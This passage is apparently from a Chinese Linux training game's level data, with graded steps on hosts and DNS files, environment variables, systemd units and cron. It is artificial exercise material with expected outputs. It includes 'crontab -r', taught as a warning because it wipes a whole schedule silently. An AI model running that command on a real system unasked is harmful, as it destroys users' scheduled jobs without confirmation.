  { id: 51, title: "三份网络配置的分工", subtitle: "🌐 「改完 hosts 怎么还是不生效」「主机名改了但提示符没变」—— 这类困惑全是因为把三份文件混成一份了：/etc/hosts 是本机手工表（优先级最高）、/etc/resolv.conf 指明去问哪台 DNS、/etc/hostname 只是这台机器自己的名字。这一关把三份读一遍，把分工划清楚。", difficulty: 2, icon: "🌐", steps: [
    { id: "read-hosts", title: "第一步：本机手工表", prompt: "先读 /etc/hosts。每一行三段：IP、主机名、别名（别名可以有多个）。", check: "127.0.0.1 localhost / 127.0.1.1 ops-lab-linux / ::1 localhost ip6-localhost ip6-loopback —— 解析域名时这张表最先被查，比任何 DNS 都优先", hint: "cat /etc/hosts", command: "cat /etc/hosts", action: "cat", outcome: { kind: "output" as const, contains: ["127.0.0.1", "127.0.1.1", "ops-lab-linux", "::1"] } },
    { id: "read-resolv", title: "第二步：去哪儿问 DNS", prompt: "hosts 里没写到的域名，就要去问 DNS 服务器了 —— 问哪台写在这个文件里。", check: "nameserver 8.8.8.8 和 8.8.4.4 是两台 DNS 的地址（按顺序问，第一台不通才问第二台）；search ops-lab.local 是「只写主机名时自动补的后缀」", hint: "cat /etc/resolv.conf", command: "cat /etc/resolv.conf", action: "cat", outcome: { kind: "output" as const, contains: ["nameserver 8.8.8.8", "nameserver 8.8.4.4", "search ops-lab.local"] } },
    { id: "read-hostname", title: "第三步：这台机器叫什么", prompt: "机器自己的名字单独存在一个文件里 —— 就一行。", check: "只有一行：ops-lab-linux。注意它和 hosts 里那一行的关系：hosts 是把「这个名字」和「127.0.1.1」绑在一起，让本机自己也能解析自己", hint: "cat /etc/hostname", command: "cat /etc/hostname", action: "cat", outcome: { kind: "output" as const, contains: "ops-lab-linux", lines: 1 } },
    { id: "hostname-cmd", title: "第四步：换个方式问同一个问题", prompt: "文件里写的是一个答案，命令读出来的往往是另一个来源。用 hostname 命令问一遍。", check: "还是 ops-lab-linux —— 同一个名字，两种读法（hostnamectl 那种命令真正读的也是 /etc/hostname）", hint: "hostname", command: "hostname", action: "hostname", outcome: { kind: "output" as const, contains: "ops-lab-linux", lines: 1 } },
    { id: "strip-comments", title: "第五步：只看有效行", prompt: "配置文件里常有注释行。这台机器的 hosts 里没有注释，但真实机器上一定有一堆 —— 用反选把注释行去掉，只留真正生效的解析记录。", check: "三行有效记录，一行注释都不剩 —— 看配置文件的通用姿势：先 grep -v '^#' 过滤掉注释再读", hint: "grep -v '^#' /etc/hosts", command: "grep -v '^#' /etc/hosts", action: "grep-v", outcome: { kind: "output" as const, contains: ["127.0.0.1", "127.0.1.1", "::1"], notContains: "#", lines: 3 } },
  ]},
  { id: 52, title: "三种「环境变量」互不相干", subtitle: "🔧 「我明明设了变量怎么没生效？」—— 因为环境变量有三套互不相干的作用域：/etc/environment 登录时读、只认 KEY=VALUE；/etc/profile 登录 shell 跑一遍、要 export；~/.bashrc 每开一个交互 shell 都跑一遍、顺手定义别名。这一关把三份都读一遍，再看当前这个 shell 里到底有哪些变量。", difficulty: 4, icon: "🔧", steps: [
    { id: "read-environment", title: "第一步：最简的那一份", prompt: "/etc/environment 是登录时最早被读的一份。看一眼它的格式 —— 只有一行，而且写法很特殊。", check: "PATH=\"/usr/local/sbin:...\" —— 一行一个 KEY=VALUE，没有 export 这个词，也不做变量展开（这里写的字符串就是最终值）", hint: "cat /etc/environment", command: "cat /etc/environment", action: "cat", outcome: { kind: "output" as const, contains: "/usr/local/sbin:/usr/local/bin:/usr/sbin", lines: 1 } },
    { id: "read-profile", title: "第二步：登录 shell 的那一份", prompt: "第二个是 /etc/profile：只在「登录 shell」里被执行一次，所以里面能看到 export 这样的语法。", check: "export PATH=... 和 umask 022 两行 —— export 才是「把变量交给子进程」的动作；umask 决定新建文件的默认权限", hint: "cat /etc/profile", command: "cat /etc/profile", action: "cat", outcome: { kind: "output" as const, contains: ["export PATH", "umask 022"] } },
    { id: "read-bashrc", title: "第三步：每开一个 shell 都跑的那一份", prompt: "第三个是家目录下的 ~/.bashrc。它管的是你这个交互 shell 的日常设置，所以别名、提示符、历史记录条数都住在里面。", check: "HISTSIZE=1000（历史记多少条）、PS1='...'（提示符长什么样）、一堆 alias（ll、la、grep --color）、export EDITOR=vim —— 每开一个终端它都会被重跑一遍", hint: "cat ~/.bashrc", command: "cat ~/.bashrc", action: "cat", outcome: { kind: "output" as const, contains: ["HISTSIZE=1000", "alias ll=", "export EDITOR=vim", "PS1="] } },
    { id: "echo-path", title: "第四步：当前 shell 现在拿到的是什么", prompt: "文件归文件，你手上这个 shell 实际带着什么值才算数。把 PATH 打出来。", check: "和 /etc/profile 里写的那串一样 —— 说明这一层确实生效了。改完文件没重开会话，看到的就是旧值，这就是「改了没生效」的头号原因", hint: "echo $PATH", command: "echo $PATH", action: "echo", outcome: { kind: "output" as const, contains: "/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin" } },
    { id: "list-env", title: "第五步：一次看全部变量", prompt: "PATH 只是一个。把当前这个进程带着的所有变量都列出来。", check: "HOME、HOSTNAME、LANG、LOGNAME、PATH、PWD、SHELL、TERM、USER 都在 —— 注意这一屏是「进程的环境」，不是任何文件的原文：文件只是往这里灌值的来源之一", hint: "env", command: "env", action: "env", outcome: { kind: "output" as const, contains: ["HOME=/home/student", "SHELL=/bin/bash", "USER=student", "LANG=en_US.UTF-8"] } },
    { id: "source-bashrc", title: "第六步：不重开会话就让它生效", prompt: "改完 ~/.bashrc 想马上用，不用关终端 —— 让当前 shell 把这份文件再执行一遍就行。跑完注意看终端有没有输出，然后确认文件里那个变量真的进来了。", check: "source 本身一个字都不打（真机成功时就是静默的）；但当前 shell 从此有了文件里那套别名和变量 —— 比如 EDITOR 现在是 vim（文件里最后那几行 export 出来的）", hint: "source ~/.bashrc", command: "source ~/.bashrc", action: "source", outcome: { kind: "env" as const, key: "EDITOR", value: "vim" } },
  ]},
  { id: 53, title: "systemd unit 的三段结构", subtitle: "⚙️ 前面每一关都在跟命令打交道，这一关读的是一份「说明书」：systemd 的 unit 文件。它被方括号切成三段 —— 这是什么、怎么跑、怎么随开机启动。看懂这三段，机器上半数服务的问题你都能自己查下去。", difficulty: 3, icon: "⚙️", steps: [
    { id: "list-units", title: "第一步：先看 unit 都住在哪", prompt: "先列一下这台机器装了哪些 unit 文件。注意它们的目录 —— 这是软件包自带 unit 的家。", check: "目录里只有 check-disk.service —— 软件包自带的 unit 装在 /usr/lib/systemd/system；管理员自己写的放 /etc/systemd/system，同名的会盖住前者", hint: "ls -l /usr/lib/systemd/system", command: "ls -l /usr/lib/systemd/system", action: "ls-long", outcome: { kind: "output" as const, contains: ["check-disk.service", "-rw-r--r--"] } },
    { id: "status", title: "第二步：它现在是什么状态", prompt: "先问 systemd：这个服务怎么样了。这一步看的是它给你的两行结论。", check: "Loaded: loaded (...; enabled) 是「开机自启已经打开」，Active: inactive (dead) 是「现在没在跑」—— 一个是配置、一个是当前状态，两行别混着读", hint: "systemctl status check-disk", command: "systemctl status check-disk", action: "systemctl", outcome: { kind: "output" as const, contains: ["● check-disk.service", "Loaded: loaded", "inactive (dead)"] } },
    { id: "cat-unit", title: "第三步：读 unit 原文，找出三段", prompt: "把文件原文读出来，看清它被方括号切成的三段。这三段各自管一件事。", check: "[Unit] 是「这是什么、依赖谁」；[Service] 是「怎么跑它」（Type / User / WorkingDirectory / ExecStart）；[Install] 是「enable 的时候把自己挂到哪个目标上」", hint: "cat /usr/lib/systemd/system/check-disk.service", command: "cat /usr/lib/systemd/system/check-disk.service", action: "cat", outcome: { kind: "output" as const, contains: ["[Unit]", "[Service]", "[Install]", "WantedBy=multi-user.target"] } },
    { id: "grep-execstart", title: "第四步：找出「它到底跑什么」", prompt: "三段里最常要查的是 [Service] 里的启动命令。把它单独拎出来 —— 看清它指的是哪个脚本。", check: "ExecStart=/usr/local/bin/check-disk.sh —— 和 /usr/local/bin 里那支巡检脚本对得上。服务起不来的时候，第一个要核对的就是这一行", hint: "grep ExecStart /usr/lib/systemd/system/check-disk.service", command: "grep ExecStart /usr/lib/systemd/system/check-disk.service", action: "grep", outcome: { kind: "output" as const, contains: "ExecStart=/usr/local/bin/check-disk.sh" } },
    { id: "is-enabled", title: "第五步：开机自启到底开没开", prompt: "题外话收一句：status 里那个 enabled 是哪来的？换个更直接的命令问一遍。", check: "enabled —— 它的依据就是 [Install] 里的 WantedBy=multi-user.target：enable 做的事就是在 multi-user.target.wants/ 下建一个指向这个 unit 的符号链接", hint: "systemctl is-enabled check-disk", command: "systemctl is-enabled check-disk", action: "systemctl", outcome: { kind: "output" as const, contains: "enabled", lines: 1 } },
    { id: "systemctl-cat", title: "第六步：让 systemd 把原文交出来", prompt: "最后换个姿势读同一个文件：不用 cat，让 systemctl 自己把「它眼里这份 unit 长什么样」打出来。", check: "开头多了一行 # /usr/lib/systemd/system/check-disk.service —— 那是 systemd 告诉你「这份配置是从哪个文件读来的」。机器上 unit 散落在好几个目录，这行就是权威答案", hint: "systemctl cat check-disk", command: "systemctl cat check-disk", action: "systemctl", outcome: { kind: "output" as const, contains: ["# /usr/lib/systemd/system/check-disk.service", "ExecStart=/usr/local/bin/check-disk.sh"] } },
  ]},

  // ── Phase 11: 定时任务从看懂到写对 (54-60) ──
  // 这一族七关围着同一件事转：一个计划表可能有三个家（自己的、系统的、软件包的），
  // 五个时间字段的顺序是死的，写错一个字符 crontab 就整份拒绝。
  // 从「看懂」到「改对」再到「删掉」，每关都在真的计划表文件上动手。
  { id: 54, title: "看懂计划表：三处存放位置", subtitle: "⏰ 一个计划表可能有三个家：自己的（crontab -l 看）、系统级的 /etc/crontab、软件包丢进 /etc/cron.d 的碎片。最要命的是格式不一样 —— 后面两份中间多一列「以谁的身份跑」。这一关先把三处都找到，再把那一列指出来。", difficulty: 3, icon: "⏰", steps: [
    { id: "own-crontab", title: "第一步：先看自己的那份", prompt: "每个用户都可以有自己的计划表。先看你自己的。", check: "*/5 * * * * /usr/local/bin/check-disk.sh —— 五个时间字段加一条命令，没有别的列", hint: "crontab -l", command: "crontab -l", action: "crontab-list", outcome: { kind: "output" as const, contains: "*/5 * * * * /usr/local/bin/check-disk.sh", lines: 1 } },
    { id: "system-crontab", title: "第二步：系统级的那份", prompt: "再读系统自己的计划表 /etc/crontab。这份和你的那份有一处结构上的区别，一眼就能看出来。", check: "多了两行 SHELL=/bin/sh、PATH=... 的变量设置；而且任务行里「五个时间字段」和命令之间多了一列 user —— 系统级的要说明「这条以谁的身份跑」", hint: "cat /etc/crontab", command: "cat /etc/crontab", action: "cat", outcome: { kind: "output" as const, contains: ["SHELL=/bin/sh", "# m h dom mon dow user", "run-parts"] } },
    { id: "cron-d", title: "第三步：软件包丢进来的碎片", prompt: "第三种家是 /etc/cron.d/：软件包安装时不想动你的系统表，就在这个目录里丢一个小文件。看一眼里面的内容。", check: "*/5 * * * * root /usr/lib/sysstat/sa1 1 1 —— 和 /etc/crontab 一样带 user 列（这里是 root），所以软件包的任务照样能指定身份", hint: "cat /etc/cron.d/sysstat", command: "cat /etc/cron.d/sysstat", action: "cat", outcome: { kind: "output" as const, contains: "*/5 * * * * root /usr/lib/sysstat/sa1 1 1" } },
    { id: "ls-cron-d", title: "第四步：这份碎片是什么权限", prompt: "系统会读这个目录下所有文件，所以它的权限和属主也有讲究。列一下看。", check: "-rw-r--r-- root root —— 普通用户能读、改不了（root 属主 + 644）：这正是「系统级任务不该被普通用户动」的落法", hint: "ls -l /etc/cron.d", command: "ls -l /etc/cron.d", action: "ls-long", outcome: { kind: "output" as const, contains: ["sysstat", "-rw-r--r--", "root"] } },
    { id: "spool-denied", title: "第五步：你自己的那份到底存在哪个文件里", prompt: "既然有三处位置，那 `crontab -l` 读的是哪个文件？答案在 /var/spool/cron/crontabs/ 里 —— 先试着直接列这个目录，看会发生什么。", check: "Permission denied —— 这个目录是 1730 root:crontab，普通用户连列都列不了。所以才必须用 crontab 命令当「代理」，不能自己 cat 文件", hint: "ls -l /var/spool/cron/crontabs", command: "ls -l /var/spool/cron/crontabs", action: "ls-long", expectError: true, outcome: { kind: "output" as const, contains: "Permission denied" } },
    { id: "spool-as-root", title: "第六步：换成 root 看一眼目录本体", prompt: "权限挡住了普通用户，那就用 sudo 从 root 的身份看一眼：你的计划表在磁盘上到底是个什么文件。", check: "-rw------- student student student（和 root）—— 每个用户一个 600 的文件，只有本人能读。crontab 命令就是在帮你安全地读写它", hint: "sudo ls -l /var/spool/cron/crontabs", command: "sudo ls -l /var/spool/cron/crontabs", action: "ls-long", outcome: { kind: "output" as const, contains: ["-rw-------", "student", "root"] } },
  ]},
  { id: 55, title: "五个时间字段：顺序是死的", subtitle: "🔢 五分钟跑一次的巡检太频繁了。动手改之前，先把这五个字段一个个认下来：分、时、日、月、周 —— 顺序永远是这一串，星号是「每一个」。这一关先学会读现成的，再用一条替换命令把它改掉，最后自己写一条带范围的。", difficulty: 4, icon: "🔢", steps: [
    { id: "read-five", title: "第一步：把现有这行拆成五段读", prompt: "先看你自己的那条任务，把它从左边拆开：五个字段各管一段时间单位。", check: "*/5 是「每 5 分钟」（星号斜杠 n = 每隔 n 个单位）、后面四个星号分别是「每小时、每天、每月、每周任意一天」通配", hint: "crontab -l", command: "crontab -l", action: "crontab-list", outcome: { kind: "output" as const, contains: "*/5 * * * *" } },
    { id: "freq-change", title: "第二步：把每 5 分钟改成每 2 分钟", prompt: "巡检太勤了，改成每 2 分钟一次。这条任务已经存在，改存量内容不能靠插入模式（那只能往后加）—— 用 vim 的替换命令把第一段换掉。", check: "计划表里现在是 */2 * * * * /usr/local/bin/check-disk.sh —— 只动了第一段，后面四段和命令原样不动", hint: "crontab -e 之后在命令模式敲：:%s|*/5 * * * *|*/2 * * * *| 再 :wq", command: "crontab -e", action: "vim", vimSubstitute: ":%s|*/5 * * * *|*/2 * * * *|", outcome: { kind: "crontab" as const, count: 1, has: { schedule: "*/2 * * * *", command: "check-disk.sh" } } },
    { id: "verify-freq", title: "第三步：复核改完的结果", prompt: "改完必须回头看一眼真文件（不要相信记忆）。", check: "第一段变成了 */2，命令还是那支巡检脚本", hint: "crontab -l", command: "crontab -l", action: "crontab-list", outcome: { kind: "output" as const, contains: "*/2 * * * *", notContains: "*/5" } },
    { id: "add-range", title: "第四步：写一条「每月 1 到 15 号」的", prompt: "再补一条备份任务：只在每月 1 到 15 号的凌晨 2:30 跑一次。第三个字段写范围而不是星号，用连接号表示「从这个到那个」。", check: "计划表里多出 30 2 1-15 * * /usr/local/bin/backup.sh —— 第 3 段 1-15 就是「1 号到 15 号」，第 4 段星号是「每个月」", hint: "crontab -e，插入模式敲：30 2 1-15 * * /usr/local/bin/backup.sh 然后 :wq", command: "crontab -e", action: "vim", vimAppend: "30 2 1-15 * * /usr/local/bin/backup.sh", outcome: { kind: "crontab" as const, count: 2, has: { schedule: "30 2 1-15 * *", command: "backup.sh" } } },
    { id: "verify-two", title: "第五步：两条一起复核", prompt: "现在计划表里应该正好两条。整份读出来，逐段核对一遍。", check: "第一行每 2 分钟巡检、第二行每月 1-15 号凌晨 2:30 备份 —— 两条任务的五个字段都在原来的位置上", hint: "crontab -l", command: "crontab -l", action: "crontab-list", outcome: { kind: "output" as const, contains: ["*/2 * * * *", "30 2 1-15 * *"], lines: 2 } },
  ]},
  { id: 56, title: "手写第一条任务", subtitle: "✍️ 从零开始写一条：每天早 7 点跑一次健康检查。这一关的重点不在表达式，而在两个生产上的真实坑 —— 命令必须写绝对路径（cron 的 PATH 短得可怜），脚本必须自己带执行权限（cron 不会替你 chmod）。", difficulty: 3, icon: "✍️", steps: [
    { id: "write-task", title: "第一步：手写这一行", prompt: "用 crontab -e 打开计划表：在末尾新起一行，写一条「每天 7 点整跑一次健康检查」的任务。命令要写绝对路径。", check: "计划表里出现 0 7 * * * /usr/local/bin/health-check.sh —— 第 1 段 0 是「整点」、第 2 段 7 是「7 点」、后面三个星号是「每天」", hint: "crontab -e，插入模式敲：0 7 * * * /usr/local/bin/health-check.sh 然后 :wq", command: "crontab -e", action: "vim", vimAppend: "0 7 * * * /usr/local/bin/health-check.sh", outcome: { kind: "crontab" as const, count: 2, has: { schedule: "0 7 * * *", command: "health-check.sh" } } },
    { id: "verify-task", title: "第二步：复核这一条", prompt: "读一遍计划表，确认时间字段和命令都对。", check: "整行是 0 7 * * * /usr/local/bin/health-check.sh", hint: "crontab -l", command: "crontab -l", action: "crontab-list", outcome: { kind: "output" as const, contains: "0 7 * * * /usr/local/bin/health-check.sh" } },
    { id: "script-perm", title: "第三步：看一眼这个脚本自己有没有执行权限", prompt: "任务写得再对，脚本没执行权限也是白写 —— 这是「到点了没跑」最常见的根因。看它的权限位。", check: "-rwxr-xr-x（前三组里都有 x）—— 脚本自己能被执行。真机上最常见的坑就是拷过去的脚本掉了执行位，cron 报 Permission denied，而且这个错只写进系统日志，终端上什么都看不到", hint: "ls -l /usr/local/bin/health-check.sh", command: "ls -l /usr/local/bin/health-check.sh", action: "ls-long", outcome: { kind: "output" as const, contains: ["-rwxr-xr-x", "health-check.sh"] } },
    { id: "read-script", title: "第四步：这脚本到底干了什么", prompt: "任务行写了脚本名，出了问题就得知道里面是什么。读一遍。", check: "第一行 #!/bin/sh 是「用哪个解释器跑我」（没有它就得手工指定 sh）；下面 set -eu 是「出错就退出、用到没定义的变量也报错」—— 脚本的第一行几乎永远是这个", hint: "cat /usr/local/bin/health-check.sh", command: "cat /usr/local/bin/health-check.sh", action: "cat", outcome: { kind: "output" as const, contains: ["#!/bin/sh", "health-check"] } },
    { id: "why-absolute", title: "第五步：为什么必须写绝对路径", prompt: "最后回答第一步那个要求：为什么不能只写 health-check.sh。看看你当前 shell 的 PATH 有多长。", check: "一长串目录 —— 而 cron 拉起来的进程只带一个很短的 PATH（大致只有 /usr/bin:/bin），所以任务行里写裸命令名，它根本找不到。这就是「手动能跑、cron 里不跑」的经典原因", hint: "echo $PATH", command: "echo $PATH", action: "echo", outcome: { kind: "output" as const, contains: "/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin" } },
  ]},
  { id: 57, title: "工作日早 9 点：周字段怎么读", subtitle: "🗓 周字段是最容易写错的一个：0 和 7 都算周日、1 到 5 是周一到周五、名字缩写也认。把巡检从「每 5 分钟」改成「工作日 9 点」，再补一条只在周日跑的备份，两条摆在一起看，五个字段的顺序就刻进脑子了。", difficulty: 3, icon: "🗓", steps: [
    { id: "weekday-edit", title: "第一步：改成工作日 9 点", prompt: "把现在这条每 5 分钟跑一次的巡检，改成「周一到周五 9 点整跑一次」。整行替换掉，命令部分不动。", check: "计划表里变成 0 9 * * 1-5 /usr/local/bin/check-disk.sh —— 第 5 段 1-5 就是周一到周五，写成 1-5 比写五个数字清楚得多", hint: "crontab -e，命令模式敲：:%s|*/5 * * * *|0 9 * * 1-5| 再 :wq", command: "crontab -e", action: "vim", vimSubstitute: ":%s|*/5 * * * *|0 9 * * 1-5|", outcome: { kind: "crontab" as const, count: 1, has: { schedule: "0 9 * * 1-5", command: "check-disk.sh" } } },
    { id: "verify-weekday", title: "第二步：复核", prompt: "读一遍确认改对了。", check: "0 9 * * 1-5 /usr/local/bin/check-disk.sh", hint: "crontab -l", command: "crontab -l", action: "crontab-list", outcome: { kind: "output" as const, contains: "0 9 * * 1-5", notContains: "*/5" } },
    { id: "sunday-task", title: "第三步：补一条周日凌晨的备份", prompt: "在下面新起一行：每周日凌晨 3 点整备份一次。周字段写数字 —— 记住周日是 0。", check: "计划表里多出 0 3 * * 0 /usr/local/bin/backup.sh —— 第 5 段 0 就是周日（写 7 也是同一个意思，因为一周有七天、星期天既排头也排尾）", hint: "crontab -e，插入模式敲：0 3 * * 0 /usr/local/bin/backup.sh 然后 :wq", command: "crontab -e", action: "vim", vimAppend: "0 3 * * 0 /usr/local/bin/backup.sh", outcome: { kind: "crontab" as const, count: 2, has: { schedule: "0 3 * * 0", command: "backup.sh" } } },
    { id: "verify-two", title: "第四步：两条并排读一遍", prompt: "整份读出来，专门再看一眼第 5 段：一条是 1-5、一条是 0。", check: "0 9 * * 1-5（工作日早 9 点）和 0 3 * * 0（周日凌晨 3 点）—— 前四段一眼对，第 5 段决定它在一周的哪天跑", hint: "crontab -l", command: "crontab -l", action: "crontab-list", outcome: { kind: "output" as const, contains: ["0 9 * * 1-5", "0 3 * * 0"], lines: 2 } },
    { id: "name-alias", title: "第五步：用名字写也一样", prompt: "数字记不住没关系。把周日那个 0 改成它的英文缩写，crontab 一样认。", check: "计划表里那行变成 0 3 * * sun /usr/local/bin/backup.sh —— sun/mon/tue/wed/thu/fri/sat 都可以当数字用，月份也一样（jan 到 dec）", hint: "crontab -e，命令模式敲：:%s|0 3 * * 0|0 3 * * sun| 再 :wq", command: "crontab -e", action: "vim", vimSubstitute: ":%s|0 3 * * 0|0 3 * * sun|", outcome: { kind: "crontab" as const, count: 2, has: { schedule: "0 3 * * sun", command: "backup.sh" } } },
  ]},
  { id: 58, title: "用 -u 看别人的计划表", subtitle: "🅰️ 每台机器上都有一份 root 的计划表 —— 凌晨 3 点那次更新检查就是它干的。看它、改它都要带一个开关说明「是谁的」，而且只有 root 才能用这个开关（普通用户敲一下会被当场顶回来）。这一关把「看别人的」和「改别人的」各走一遍。", difficulty: 4, icon: "🅰️", steps: [
    { id: "root-list", title: "第一步：看 root 的计划表", prompt: "root 也有自己的计划表。用 sudo 加上指名道姓的开关，把它的内容读出来。", check: "0 3 * * * /usr/sbin/check-updates.sh —— 每天凌晨 3 点检查系统更新。root 的任务和你的在同一个目录下，只是文件名不同", hint: "sudo crontab -u root -l", command: "sudo crontab -u root -l", action: "crontab-list", outcome: { kind: "output" as const, contains: "0 3 * * * /usr/sbin/check-updates.sh" } },
    { id: "own-list", title: "第二步：不带开关看的是自己", prompt: "对照一下：不加那个开关的时候，看到的是谁的计划表？", check: "是你自己的那条巡检 —— 不带 -u 默认就是当前用户，这是最省事的写法（看自己从来不用加开关）", hint: "crontab -l", command: "crontab -l", action: "crontab-list", outcome: { kind: "output" as const, contains: "check-disk.sh", notContains: "check-updates" } },
    { id: "u-denied", title: "第三步：普通用户不许指名道姓", prompt: "现在不要 sudo，直接带上那个开关看 root 的。看清楚它给你的答复 —— 这是权限系统的原话。", check: "crontab: must be privileged to use -u —— 不是「没权限读」，是「不许用 -u 这个开关」。想知道别人有什么任务，得先有 root 身份", hint: "crontab -u root -l", command: "crontab -u root -l", action: "crontab-list", expectError: true, outcome: { kind: "output" as const, contains: "must be privileged to use -u" } },
    { id: "any-user", title: "第四步：root 可以看任何人的", prompt: "反过来，root 拿 sudo 加开关，可以看这台机器上任何人的计划表。试试 student 那份。", check: "能看到你自己那条巡检 —— 运维接手一台机器时，第一步就是拿 root 把所有用户的计划表都过一遍（很多后门就藏在计划表里）", hint: "sudo crontab -u student -l", command: "sudo crontab -u student -l", action: "crontab-list", outcome: { kind: "output" as const, contains: "*/5 * * * *" } },
    { id: "edit-root", title: "第五步：给 root 的计划表加一条", prompt: "现在给 root 加一条：每周日凌晨 4 点再补一次更新检查。注意用的是谁的编辑器和谁的 -u。", check: "root 的计划表现在有两条：原来的每天 3 点，加上新的 0 4 * * 0 /usr/sbin/check-updates.sh", hint: "sudo crontab -u root -e，插入模式敲：0 4 * * 0 /usr/sbin/check-updates.sh 然后 :wq", command: "sudo crontab -u root -e", action: "vim", vimAppend: "0 4 * * 0 /usr/sbin/check-updates.sh", outcome: { kind: "crontab" as const, user: "root", count: 2, has: { schedule: "0 4 * * 0", command: "check-updates.sh" } } },
    { id: "verify-root", title: "第六步：复核 root 的计划表", prompt: "最后再看一眼 root 那份，确认两条都在。", check: "0 3 * * * 和 0 4 * * 0 各一行 —— 你自己的那份没被碰到", hint: "sudo crontab -u root -l", command: "sudo crontab -u root -l", action: "crontab-list", outcome: { kind: "output" as const, contains: ["0 3 * * *", "0 4 * * 0"], lines: 2 } },
  ]},
  { id: 59, title: "表达式写错会怎样", subtitle: "⛔ 故意写错一次，看看 crontab 怎么收拾你：星期写成 8 会怎样？答案是它把行号和字段名一起打给你，然后整份拒绝安装 —— 一条错的都不装。这一关把「被拒 → 改对 → 装上」走完一整遍，从此再看到 can't install 就知道该盯哪一行。", difficulty: 3, icon: "⛔", steps: [
    { id: "before", title: "第一步：先记住现在的样子", prompt: "动手前先看一遍现在的计划表 —— 等下要对比「被拒之后它有没有变」。", check: "只有那一条每 5 分钟的巡检", hint: "crontab -l", command: "crontab -l", action: "crontab-list", outcome: { kind: "output" as const, contains: "*/5 * * * *" } },
    { id: "write-bad", title: "第二步：写一行错的（故意的）", prompt: "新建一个文件 /tmp/weekday.cron，里面写一条「工作日 9 点跑健康检查」的任务 —— 但星期字段故意写 8。用 vim 新建、插入模式敲进去、:wq 保存。", check: "文件内容就是这一行：0 9 * * 8 /usr/local/bin/health-check.sh", hint: "vim /tmp/weekday.cron，插入模式敲：0 9 * * 8 /usr/local/bin/health-check.sh 然后 :wq", command: "vim /tmp/weekday.cron", action: "vim", vimAppend: "0 9 * * 8 /usr/local/bin/health-check.sh", outcome: { kind: "file" as const, path: "/tmp/weekday.cron", contains: "0 9 * * 8" } },
    { id: "install-bad", title: "第三步：试着把它装成计划表", prompt: "crontab 除了编辑，还能直接把一份文件装成计划表。把刚才那个文件装进去，仔细看它打出来的东西。", check: "报两行：\"/tmp/weekday.cron\":1: bad day-of-week 指出是第 1 行的 day-of-week 字段有问题（8 超出了 0-7），后面那句 errors in crontab file, can't install. 说明整份都没装进去", hint: "crontab /tmp/weekday.cron", command: "crontab /tmp/weekday.cron", action: "crontab-install", expectError: true, outcome: { kind: "output" as const, contains: ["bad day-of-week", "errors in crontab file, can't install."] } },
    { id: "still-old", title: "第四步：确认原计划表一点没变", prompt: "被拒之后最容易慌的是「我原来那条还在不在」。读一遍。", check: "还是原来那条 */5 的巡检，错的那条一点都没进去 —— 真机是整份拒绝，不是「跳过错的那条装其它」", hint: "crontab -l", command: "crontab -l", action: "crontab-list", outcome: { kind: "output" as const, contains: "*/5 * * * *", notContains: "0 9" } },
    { id: "fix-bad", title: "第五步：把 8 改成合法的工作日范围", prompt: "回到那个文件，把星期字段改成一个合法值。它已经存在了，改存量内容用替换命令。", check: "文件里那一行变成 0 9 * * 1-5 /usr/local/bin/health-check.sh —— 1-5 是周一到周五，合法", hint: "vim /tmp/weekday.cron，命令模式敲：:%s|0 9 * * 8|0 9 * * 1-5| 再 :wq", command: "vim /tmp/weekday.cron", action: "vim", vimSubstitute: ":%s|0 9 * * 8|0 9 * * 1-5|", outcome: { kind: "file" as const, path: "/tmp/weekday.cron", contains: "0 9 * * 1-5" } },
    { id: "install-good", title: "第六步：再装一次", prompt: "同一个文件、同一份内容，只是那个字段改对了。再装一遍，然后数一数计划表里还剩几条。", check: "crontab: installing new crontab —— 这次装上了。但注意它是整份覆盖：装进去之后计划表里只有这一条，原来那条每 5 分钟的巡检被顶掉了（crontab 文件名 是覆盖、不是追加 —— 想两条都要，就得在文件里把两行都写上）", hint: "crontab /tmp/weekday.cron", command: "crontab /tmp/weekday.cron", action: "crontab-install", outcome: { kind: "crontab" as const, count: 1, has: { schedule: "0 9 * * 1-5", command: "health-check.sh" } } },
    { id: "final-check", title: "第七步：最后复核一遍", prompt: "读一遍收工，看清现在表上到底剩几条。", check: "只有 0 9 * * 1-5 /usr/local/bin/health-check.sh 这一条 —— 那条 */5 的巡检已经不在了，这就是「整份覆盖」的代价", hint: "crontab -l", command: "crontab -l", action: "crontab-list", outcome: { kind: "output" as const, contains: ["0 9 * * 1-5"], notContains: "*/5 * * * *", lines: 1 } },
  ]},
  { id: 60, title: "删任务与清空计划表", subtitle: "🗑 加任务容易，删任务难。删有两种删法：把某一条停用/拿掉（别的留着），和把整张表一次性清空（crontab -r —— 它不确认、不提示、也不问你一句，误删就是这么来的）。这一关两种都走一遍，再顺手看清「删空之后 -l 会说什么」。", difficulty: 3, icon: "🗑", steps: [
    { id: "current", title: "第一步：先看现状", prompt: "动手前先看清现在有什么：一条任务，五个时间字段。", check: "*/5 * * * * /usr/local/bin/check-disk.sh", hint: "crontab -l", command: "crontab -l", action: "crontab-list", outcome: { kind: "output" as const, contains: "*/5 * * * * /usr/local/bin/check-disk.sh", lines: 1 } },
    { id: "disable", title: "第二步：把这一条停用（不是删掉）", prompt: "巡检暂时不想要了，但又不想丢掉这行内容 —— 最稳的做法是把它改成注释：行首加个井号，crontab 就当它不存在，原文还留着。改存量内容用替换命令，把整行换成一段注释。", check: "计划表里现在只剩一行以 # 开头的注释，有效任务数是 0 —— 但原文信息还在，哪天要恢复把井号去掉就行", hint: "crontab -e，命令模式敲：:%s|*/5 * * * * /usr/local/bin/check-disk.sh|# check-disk disabled| 再 :wq", command: "crontab -e", action: "vim", vimSubstitute: ":%s|*/5 * * * * /usr/local/bin/check-disk.sh|# check-disk disabled|", outcome: { kind: "crontab" as const, count: 0 } },
    { id: "verify-disable", title: "第三步：看清「注释不算任务」", prompt: "读一遍：你会看到那行注释还在，但已经没有任何任务了。", check: "输出里只有 # check-disk disabled —— crontab 读文件时跳过空行和井号开头的行，所以任务数归零、但文件内容还在", hint: "crontab -l", command: "crontab -l", action: "crontab-list", outcome: { kind: "output" as const, contains: "# check-disk disabled", notContains: "*/5 * * * *" } },
    { id: "remove-all", title: "第四步：把整张计划表清空", prompt: "现在换个更狠的：整张表不要了。crontab 有一个专门干这事的开关 —— 敲下去注意它的反应。", check: "命令静默，一个字都不打、也不问一句「确定吗」—— 这就是它最危险的地方：误敲一次，整份计划表当场消失", hint: "crontab -r", command: "crontab -r", action: "crontab-remove", outcome: { kind: "crontab" as const, absent: true } },
